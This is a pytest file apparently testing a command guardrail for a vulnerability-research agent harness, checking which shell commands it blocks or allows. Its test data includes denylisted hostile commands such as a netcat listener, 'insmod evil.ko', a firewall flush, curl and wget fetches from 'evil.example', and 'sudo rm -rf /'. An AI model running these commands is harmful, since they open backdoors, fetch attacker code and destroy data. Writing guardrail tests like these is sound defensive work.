"""ACI guardrail tests (section 7.5 denylist/allowlist)."""

from __future__ import annotations

from vulnagent.harness.aci import AciGuard


def test_denylisted_commands_rejected() -> None:
    guard = AciGuard()
    for cmd in (
        "mount /dev/sda /mnt",
        "ssh attacker@host",
        "nc -l -p 4444",
        "sudo make install",
        "docker run ubuntu",
        "insmod evil.ko",
        "iptables -F",
    ):
        decision = guard.vet(cmd)
        assert not decision.allowed, cmd
        assert decision.reason, cmd


def test_network_commands_rejected_by_default() -> None:
    guard = AciGuard()
    for cmd in ("curl http://evil.example/x", "wget http://evil.example/x", "git clone https://x"):
        decision = guard.vet(cmd)
        assert not decision.allowed, cmd


def test_build_mode_allows_build_tools() -> None:
    guard = AciGuard(build_mode=True)
    assert guard.vet("cmake -B build -DCMAKE_BUILD_TYPE=RelWithDebInfo").allowed
    assert guard.vet("make -j4").allowed
    assert guard.vet("clang-18 -fsanitize=fuzzer t.cpp").allowed
    # denylist still applies inside build mode
    assert not guard.vet("sudo rm -rf /").allowed


def test_runtime_allowlist_accepts_read_only_tools() -> None:
    guard = AciGuard()
    assert guard.vet("printf 'x'").allowed
    assert guard.vet("ls -la /workspace").allowed
    assert guard.vet("rg -n 'memcpy' /workspace/src").allowed
    # python interpreter is denylisted (use exec_python instead)
    assert not guard.vet("python3 -c 'x=1'").allowed


def test_empty_and_unparseable_rejected() -> None:
    guard = AciGuard()
    assert not guard.vet("").allowed
    assert not guard.vet("echo 'unterminated").allowed
